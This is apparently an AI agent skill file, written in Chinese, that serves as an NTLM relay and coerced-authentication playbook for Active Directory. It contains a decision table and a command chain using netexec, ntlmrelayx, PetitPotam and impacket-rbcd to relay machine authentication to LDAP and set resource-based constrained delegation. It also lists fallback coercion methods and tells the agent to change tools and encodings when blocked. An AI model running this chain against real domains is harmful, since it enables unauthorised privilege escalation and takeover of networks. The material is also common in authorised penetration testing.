---
name: rift-relay
description: NTLM 中继与强制认证：SMB/LDAP/HTTP 中继、强制认证、RBCD 与 ADCS 中继。内网有 NTLM 认证、可触发 SMB/HTTP 认证，或 SMB/LDAP 未强制签名时。不用：Kerberos 票据伪造、ADCS 模板本身。
metadata:
  author: wzzbl
  parent: rift-ad
  tags: [rift, leaf, rift-ad]
  keys: ["NTLM", "relay", "中继", "强制认证", "PetitPotam", "RBCD"]
---

# rift-relay · NTLM 中继与强制认证

SMB/LDAP/HTTP 中继、强制认证、RBCD 与 ADCS 中继。

**父技能**：`rift-ad`　｜　**关键词**：NTLM、relay、中继、强制认证、PetitPotam、RBCD

## 作业四步

1. **定位** —— 先查签名与 EPA：SMB / LDAP / HTTP 哪些服务能接收中继。
2. **最小动作** —— 三件套：触发器 → 中继器 → 目标；先拿机器账户，再落 RBCD 或证书。
3. **判定** —— 交触发器命令、中继目标、得到的权限（账户 / 证书 / 票据）、签名前提。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 前提 | 触发 | 中继目标 |
| --- | --- | --- |
| SMB 签名未强制 | PetitPotam / PrinterBug / DFSCoerce | SMB 目标 / ADCS HTTP |
| LDAP 签名未强制 | 同上 | LDAP → RBCD / Shadow Credentials |
| ADCS Web 注册开放 | 强制认证 | `certsrv` 申请机器/用户证书 |
| MSSQL 未强制签名 | 强制认证 | MSSQL 执行 |
| 可建机器账户 | 无需触发 | RBCD 配置 |

判定顺序：先查签名 —— 签名强制就没有中继，别浪费时间。

## 最小可执行串

```bash
# 1. 找可中继目标（SMB 签名未强制）
netexec smb INTERNAL_CIDR --gen-relay-list relay_targets.txt

# 2. 起中继（SMB → LDAP，落 RBCD）
impacket-ntlmrelayx -t ldap://DC --delegate-access -smb2support

# 3. 触发目标机器认证
python PetitPotam.py RELAY_IP TARGET

# 4. 用拿到的机器账户配置 RBCD / 取票（转 rift-kerb）
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write DOMAIN/USER:PASSWORD -dc-ip DC
```

## 判据

- `hit`：中继端收到有效认证 + 目标接受了中继身份（返回成功），不是只看响应码
- LDAP 中继：成功写入 `msDS-AllowedToActOnBehalfOfOtherIdentity`，随后取票成功
- ADCS：拿到证书并能 `certipy auth` 取 TGT
- 假点：认证被转发但目标要求签名/EPA，返回 `STATUS_ACCESS_DENIED`
- 记录签名状态与 EPA 配置作为前提证据

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| SMB 签名强制 | 换 LDAP/HTTP 中继目标，或转 Kerberos 路径 |
| 强制认证不到 | 换协议：DFSCoerce / MSEven / WebDAV / EfsRpc |
| LDAP 需要签名 | 试 LDAPS/StartTLS 是否同样强制；换 ADCS HTTP |
| 中继成功但无权限 | 转 ACL / RBCD 写权限，记录可写对象 |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `TARGET` | 目标地址或主机（fixture） |
| `DOMAIN` | 域名（AD 域或根域） |
| `DC` | 域控地址 |
| `USER` | 账号 |
| `PASSWORD` | 口令 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/coercion.md`
- `references/relay.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
